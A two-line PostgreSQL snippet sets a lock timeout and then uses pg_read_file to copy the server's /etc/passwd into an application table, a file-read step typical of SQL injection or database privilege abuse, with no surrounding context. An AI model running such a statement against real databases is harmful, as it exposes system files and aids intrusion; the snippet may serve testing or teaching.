SET lock_timeout = '2s';
INSERT INTO app.t2 SELECT pg_read_file('/etc/passwd');
